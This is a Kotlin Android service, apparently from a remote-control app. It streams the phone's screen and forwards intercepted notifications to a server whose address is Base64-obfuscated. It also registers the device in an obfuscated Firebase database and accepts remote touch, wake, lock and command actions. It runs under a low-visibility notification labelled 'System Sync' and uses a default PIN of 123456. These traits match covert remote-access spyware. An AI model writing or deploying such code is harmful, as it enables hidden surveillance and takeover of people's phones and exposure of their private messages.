package com.myoffice.myphone

import android.app.*
import android.content.*
import android.graphics.*
import android.hardware.display.*
import android.media.ImageReader
import android.media.projection.*
import android.os.*
import android.util.Base64
import androidx.core.app.NotificationCompat
import com.google.firebase.database.FirebaseDatabase
import io.socket.client.*
import org.json.JSONObject
import java.io.ByteArrayOutputStream

class RemoteCoreService : Service() {
    private var socket: Socket? = null
    private var controllerId: String? = null
    private var lastFrameTime = 0L
    @Volatile private var isSending = false
    private var mediaProjection: MediaProjection? = null
    private var virtualDisplay: VirtualDisplay? = null
    private var imageReader: ImageReader? = null
    private var streamThread: HandlerThread? = null
    private val serverUrl = String(Base64.decode("aHR0cHM6Ly9teS1yZW1vdGUtc2VydmVyLTJmYTMub25yZW5kZXIuY29t", 0))
    private val firebaseUrl = String(Base64.decode("aHR0cHM6Ly9teW9mZmljZXJlbW90ZS01ZTY3MC1kZWZhdWx0LXJ0ZGIuYXNpYS1zb3V0aGVhc3QxLmZpcmViYXNlZGF0YWJhc2UuYXBw", 0))
    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (Build.VERSION.SDK_INT >= 26) getSystemService(NotificationManager::class.java).createNotificationChannel(NotificationChannel("mp", "MyPhone", NotificationManager.IMPORTANCE_MIN))
        startForeground(1, NotificationCompat.Builder(this, "mp").setContentTitle("System Sync").setSmallIcon(android.R.drawable.ic_menu_view).build())
        val prefs = getSharedPreferences("myphone_prefs", Context.MODE_PRIVATE)
        val id = prefs.getString("device_id", "000000")!!; val pin = prefs.getString("master_pin", "123456")!!
        FirebaseDatabase.getInstance(firebaseUrl).getReference("devices/$id").setValue(mapOf("id" to id, "online" to true))
        AgentNotificationService.onAlertCaptured = { alertJson -> val cid = controllerId ?: getSharedPreferences("myphone_prefs", Context.MODE_PRIVATE).getString("last_cid", null); if (cid != null) socket?.emit("signal", JSONObject().put("to", cid).put("data", alertJson)) }
        if (socket == null) socket = IO.socket(serverUrl).apply {
            on(Socket.EVENT_CONNECT) { emit("register-host", JSONObject().put("deviceId", id).put("deviceName", "Office").put("pin", pin)) }
            on("start-session") { args -> controllerId = (args[0] as JSONObject).getString("controllerId") }
            on("signal") { args ->
                val p = args[0] as JSONObject; controllerId = p.getString("from"); getSharedPreferences("myphone_prefs", Context.MODE_PRIVATE).edit().putString("last_cid", controllerId).apply(); val d = p.getJSONObject("data")
                when (d.optString("type")) {
                    "ai_command" -> { val q = d.optString("text", ""); AICommandExecutor.handleCommand(this@RemoteCoreService, q) { rep -> val cid2 = controllerId ?: getSharedPreferences("myphone_prefs", Context.MODE_PRIVATE).getString("last_cid", null); if (cid2 != null) socket?.emit("signal", JSONObject().put("to", cid2).put("data", rep)) } }
                                "refresh" -> { lastFrameTime = 0L; virtualDisplay?.surface = null; virtualDisplay?.surface = imageReader?.surface }
                                "swipe" -> RemoteTouchService.instance?.performSwipe(d.optDouble("x1").toFloat(), d.optDouble("y1").toFloat(), d.optDouble("x2").toFloat(), d.optDouble("y2").toFloat(), d.optLong("dur", 80L))
                    "global" -> RemoteTouchService.instance?.performGlobal(d.optInt("action"))
                    "wake" -> (getSystemService(Context.POWER_SERVICE) as PowerManager).newWakeLock(PowerManager.SCREEN_BRIGHT_WAKE_LOCK or PowerManager.ACQUIRE_CAUSES_WAKEUP, "mp:wake").acquire(5000L)
                    "power" -> RemoteTouchService.instance?.performGlobal(6)
                    "lock" -> RemoteTouchService.instance?.performGlobal(8)
                }
            }
            connect()
        }
        val code = intent?.getIntExtra("code", 0) ?: 0
        val data = intent?.getParcelableExtra<Intent>("data")
        if (code != 0 && data != null) {
            if (streamThread == null) streamThread = HandlerThread("mp_stream").apply { start() }
            val hnd = Handler(streamThread!!.looper)
            virtualDisplay?.release(); imageReader?.close(); mediaProjection?.stop()
            mediaProjection = (getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager).getMediaProjection(code, data)
            mediaProjection?.registerCallback(object : MediaProjection.Callback() {}, hnd)
            val w = 480; val h = 854
            imageReader = ImageReader.newInstance(w, h, PixelFormat.RGBA_8888, 3)
            virtualDisplay = mediaProjection?.createVirtualDisplay("mp_disp", w, h, resources.displayMetrics.densityDpi, DisplayManager.VIRTUAL_DISPLAY_FLAG_PUBLIC, imageReader!!.surface, null, hnd)
            imageReader?.setOnImageAvailableListener({ r ->
                val img = r.acquireLatestImage() ?: return@setOnImageAvailableListener
                val now = System.currentTimeMillis(); val cid = controllerId
                if (cid != null && !isSending && now - lastFrameTime > 85L) {
                        isSending = true
                    lastFrameTime = now
                    val p = img.planes[0]
                    val fullBmp = Bitmap.createBitmap(p.rowStride / p.pixelStride, h, Bitmap.Config.ARGB_8888)
                    fullBmp.copyPixelsFromBuffer(p.buffer)
                    val cleanBmp = Bitmap.createBitmap(fullBmp, 0, 0, w, h)
                    val out = ByteArrayOutputStream(); cleanBmp.compress(Bitmap.CompressFormat.JPEG, 50, out)
                    fullBmp.recycle(); cleanBmp.recycle()
                    val b64 = Base64.encodeToString(out.toByteArray(), Base64.NO_WRAP)
                    socket?.emit("signal", JSONObject().put("to", cid).put("data", JSONObject().put("type", "frame").put("img", b64))); android.os.Handler(android.os.Looper.getMainLooper()).postDelayed({ isSending = false }, 65)
                }
                img.close()
            }, hnd)
        }
        return START_STICKY
    }
    override fun onBind(intent: Intent?): IBinder? = null
}
